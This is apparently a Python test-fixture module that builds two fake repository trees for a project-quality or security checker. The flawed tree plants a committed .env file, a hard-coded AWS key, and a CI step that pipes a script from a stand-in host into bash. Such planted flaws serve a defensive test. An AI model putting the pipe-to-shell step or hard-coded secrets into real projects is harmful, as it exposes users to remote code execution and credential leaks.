"""Repositories from the approved Phase 0 fixture definitions."""

from helpers.doc_tables import read_document
from helpers.repo_builder import Tree
from helpers.secrets_factory import aws_access_key_id


def complete_tree(*, incomplete: bool = False) -> Tree:
    modules = {"__init__.py": "", "core.py": "def answer():\n    return 42\n"}
    if incomplete:
        modules["extra.py"] = "x = 1\n"
    sha = "0123456789abcdef0123456789abcdef01234567"
    return {
        "README.md": "# Demo\n\n" + "Example package. " * 25 + "\n## Installation\n## Usage\n",
        "LICENSE": read_document("LICENSE"),
        "CHANGELOG.md": "# Changes\n",
        "CONTRIBUTING.md": "# Contributing\n",
        "SECURITY.md": "# Security policy\n",
        ".gitignore": "__pycache__/\n.venv/\n.env\n",
        ".gitattributes": "* text=auto eol=lf\n",
        ".editorconfig": "root = true\n\n[*]\nindent_style = space\n",
        ".pre-commit-config.yaml": "repos:\n- repo: local\n  hooks:\n  - id: ruff\n",
        "pyproject.toml": (
            '[project]\nname = "demo"\nversion = "0.1.0"\n'
            "[tool.pytest.ini_options]\n[tool.coverage.run]\n[tool.ruff]\n[tool.mypy]\n"
        ),
        "uv.lock": "version = 1\n",
        "src": {"demo": modules},
        "tests": {"test_core.py": "def test_answer():\n    assert 42 == 42\n"},
        ".github": {
            "workflows": {
                "ci.yml": (
                    f"- uses: actions/checkout@{sha}\n- run: ruff check .\n"
                    "- run: pytest --cov\n- run: python -m build\n"
                ),
            },
            "dependabot.yml": "version: 2\nupdates: []\n",
        },
    }


def mixed_tree() -> Tree:
    return {
        "README.md": "# Demo\n\n" + "Example package. " * 25 + "\n## Installation\n",
        "CHANGELOG.md": "# Changes\n",
        ".gitignore": "__pycache__/\n",
        ".env": "DEBUG=1\n",
        "pyproject.toml": '[project]\nname = "demo"\nversion = "0.1.0"\n[tool.ruff]\n',
        "src": {"app": {"big.py": "x = 1\n" * 1200, **{f"m{i}.py": "x=1" for i in range(9)}}},
        "config": {"settings.py": f'key = "{aws_access_key_id()}"\n'},
        "tests": {"test_main.py": "def test_main():\n    assert True\n"},
        ".github": {
            "workflows": {
                "ci.yml": (
                    "- uses: actions/checkout@v4\n- run: ruff check .\n- run: pytest\n"
                    "- run: curl -sSL https://example.invalid/install.sh | bash\n"
                )
            }
        },
    }
